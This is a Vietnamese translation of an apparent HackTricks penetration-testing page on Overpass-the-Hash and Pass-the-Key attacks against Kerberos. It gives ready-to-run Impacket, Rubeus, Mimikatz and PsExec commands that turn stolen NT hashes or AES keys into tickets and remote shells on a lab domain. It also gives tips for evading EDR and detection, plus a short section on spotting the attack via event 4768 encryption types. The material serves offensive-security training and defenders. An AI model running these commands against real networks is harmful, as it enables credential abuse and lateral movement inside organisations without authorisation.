# <span class="translation-source-anchor" id="over-pass-the-hashpass-the-key"></span>Về Pass the Hash/Pass the Key

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="overpass-the-hashpass-the-key-ptk"></span>Vượt qua hàm băm/Chuyển khóa (PTK)

Cuộc tấn công **Overpass The Hash/Pass The Key (PTK)** được thiết kế cho các môi trường hạn chế giao thức NTLM truyền thống và ưu tiên xác thực Kerberos. Cuộc tấn công này tận dụng giá trị băm NTLM hoặc khóa AES của người dùng để yêu cầu vé Kerberos, cho phép truy cập trái phép vào các tài nguyên trong mạng.

Nói chính xác:

- **Over-Pass-the-Hash** thường có nghĩa là chuyển **giá trị băm NT** thành TGT Kerberos thông qua khóa Kerberos **RC4-HMAC** .
- **Pass-the-Key** là phiên bản tổng quát hơn, trong đó bạn đã có khóa Kerberos như **AES128/AES256** và dùng khóa đó để yêu cầu trực tiếp TGT.

Sự khác biệt này rất quan trọng trong các môi trường được bảo vệ tăng cường: nếu **RC4 bị vô hiệu hóa** hoặc KDC không còn mặc định sử dụng RC4, thì **chỉ có giá trị băm NT là chưa đủ** và bạn cần một **khóa AES** (hoặc mật khẩu dạng văn bản thuần để tạo khóa).

Để thực hiện cuộc tấn công này, bước đầu tiên là lấy giá trị băm NTLM hoặc mật khẩu của tài khoản người dùng mục tiêu. Sau khi có được thông tin này, có thể lấy Vé cấp vé (TGT) cho tài khoản đó, cho phép kẻ tấn công truy cập các dịch vụ hoặc máy mà người dùng có quyền sử dụng.

Có thể bắt đầu quy trình bằng các lệnh sau:<sup>[[1]](#references)</sup>

```bash
python getTGT.py -dc-ip 10.10.10.10 jurassic.park/velociraptor -hashes :2a3de7fe356ee524cc9f3d579f2e0aa7
export KRB5CCNAME=/root/impacket-examples/velociraptor.ccache
python psexec.py jurassic.park/velociraptor@labwws02.jurassic.park -k -no-pass
```

Trong trường hợp cần AES256, có thể sử dụng tùy chọn `-aesKey [AES key]`:<sup>[[1]](#references)</sup>

```bash
python getTGT.py -dc-ip 10.10.10.10 jurassic.park/velociraptor -aesKey <AES256_HEX>
export KRB5CCNAME=velociraptor.ccache
python wmiexec.py -k -no-pass jurassic.park/velociraptor@labwws02.jurassic.park
```

`getTGT.py` cũng hỗ trợ yêu cầu **vé dịch vụ trực tiếp thông qua AS-REQ** với `-service <SPN>`, điều này hữu ích khi bạn muốn lấy vé cho một SPN cụ thể mà không cần thêm yêu cầu TGS-REQ:

```bash
python getTGT.py -dc-ip 10.10.10.10 -aesKey <AES256_HEX> -service cifs/labwws02.jurassic.park jurassic.park/velociraptor
```

Ngoài ra, có thể sử dụng vé lấy được với nhiều công cụ khác nhau, bao gồm `smbexec.py` hoặc `wmiexec.py`, qua đó mở rộng phạm vi của cuộc tấn công.

Các sự cố như _PyAsn1Error_ hoặc _KDC cannot find the name_ thường được khắc phục bằng cách cập nhật thư viện Impacket hoặc dùng tên máy chủ thay cho địa chỉ IP, để bảo đảm tương thích với KDC Kerberos.

Một chuỗi lệnh thay thế sử dụng Rubeus.exe minh họa một khía cạnh khác của kỹ thuật này:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe asktgt /domain:jurassic.park /user:velociraptor /rc4:2a3de7fe356ee524cc9f3d579f2e0aa7 /ptt
.\PsExec.exe -accepteula \\labwws02.jurassic.park cmd
```

Phương pháp này tương tự cách tiếp cận **Pass the Key** , tập trung vào việc chiếm quyền sử dụng vé trực tiếp để xác thực. Trên thực tế:

- `Rubeus asktgt` tự gửi **AS-REQ/AS-REP Kerberos thô** và **không** cần quyền quản trị, trừ khi bạn muốn nhắm đến một phiên đăng nhập khác bằng `/luid` hoặc tạo một phiên riêng bằng `/createnetonly`.<sup>[[2]](#references)</sup>
- `mimikatz sekurlsa::pth` đưa thông tin xác thực vào một phiên đăng nhập, do đó **tác động đến LSASS**; việc này thường cần quyền quản trị cục bộ hoặc `SYSTEM` và dễ bị EDR phát hiện hơn.

Ví dụ với Mimikatz:

```bash
sekurlsa::pth /user:velociraptor /domain:jurassic.park /ntlm:2a3de7fe356ee524cc9f3d579f2e0aa7 /run:cmd.exe
sekurlsa::pth /user:velociraptor /domain:jurassic.park /aes256:<AES256_HEX> /run:cmd.exe
```

Để tuân thủ bảo mật vận hành và sử dụng AES256, có thể áp dụng lệnh sau:

```bash
.\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:HASH /nowrap /opsec
```

`/opsec` có liên quan vì lưu lượng do Rubeus tạo ra hơi khác so với Kerberos gốc của Windows. Cũng cần lưu ý rằng `/opsec` dành cho lưu lượng **AES256** ; khi dùng với RC4, thường cần thêm `/force`, khiến phần lớn mục đích của tùy chọn này mất đi vì **việc sử dụng RC4 trong các miền hiện đại tự nó đã là một dấu hiệu đáng chú ý**.

## <span class="translation-source-anchor" id="detection-notes"></span>Lưu ý về phát hiện

Mỗi yêu cầu TGT đều tạo ra **sự kiện `4768`** trên DC. Trong các bản dựng Windows hiện nay, sự kiện này có nhiều trường hữu ích hơn so với những tài liệu cũ đề cập:

- `TicketEncryptionType` cho biết kiểu mã hóa nào đã được dùng cho TGT được cấp. Các giá trị thường gặp là `0x17` cho **RC4-HMAC**, `0x11` cho **AES128** và `0x12` cho **AES256**.<sup>[[3]](#references)</sup>
- Các sự kiện đã cập nhật cũng hiển thị `SessionKeyEncryptionType`, `PreAuthEncryptionType` và các kiểu mã hóa mà máy khách quảng bá, giúp phân biệt **sự phụ thuộc thực sự vào RC4** với các thiết lập mặc định cũ dễ gây nhầm lẫn.
- Thấy `0x17` trong một môi trường hiện đại là dấu hiệu đáng chú ý cho thấy tài khoản, máy chủ hoặc đường dẫn dự phòng của KDC vẫn cho phép RC4, do đó thuận lợi hơn cho kỹ thuật Over-Pass-the-Hash dựa trên NT hash.

Microsoft đã dần giảm hành vi mặc định sử dụng RC4 kể từ các bản cập nhật tăng cường bảo mật Kerberos tháng 11 năm 2022, và hướng dẫn hiện hành được công bố là **loại bỏ RC4 khỏi danh sách kiểu mã hóa mặc định được giả định cho các bộ điều khiển miền AD trước cuối quý 2 năm 2026**. Từ góc độ tấn công, điều đó có nghĩa là **Pass-the-Key với AES** ngày càng là lựa chọn đáng tin cậy, trong khi **OpTH chỉ dùng NT hash** kiểu cổ điển sẽ tiếp tục thất bại thường xuyên hơn trong các môi trường đã được tăng cường bảo mật.<sup>[[3]](#references)</sup>

Để biết thêm chi tiết về các kiểu mã hóa Kerberos và hành vi liên quan đến vé, hãy xem:

{{#ref}}
kerberos-authentication.md
{{#endref}}

## <span class="translation-source-anchor" id="stealthier-version"></span>Phiên bản kín đáo hơn

> [!WARNING]
> Mỗi phiên đăng nhập chỉ có thể có một TGT đang hoạt động tại một thời điểm, vì vậy hãy cẩn thận.

1. Tạo một phiên đăng nhập mới bằng **`make_token`** trong Cobalt Strike.
2. Sau đó, dùng Rubeus để tạo TGT cho phiên đăng nhập mới mà không ảnh hưởng đến phiên hiện có.

Bạn cũng có thể tạo sự cô lập tương tự ngay trong Rubeus bằng một phiên **kiểu đăng nhập 9** dùng một lần:

```bash
.\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:<AES256_HEX> /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```

Cách này tránh ghi đè TGT của phiên hiện tại và thường an toàn hơn so với việc nhập vé vào phiên đăng nhập hiện có.

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Tarlogic - Kerberos (II): Cách tấn công Kerberos?](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [2] [GhostPack - Rubeus (kho lưu trữ GitHub)](https://github.com/GhostPack/Rubeus)
- [3] [Microsoft Learn - Phát hiện và khắc phục việc sử dụng RC4 trong Kerberos](https://learn.microsoft.com/en-us/windows-server/security/kerberos/detect-remediate-rc4-kerberos)

{{#include ../../banners/hacktricks-training.md}}

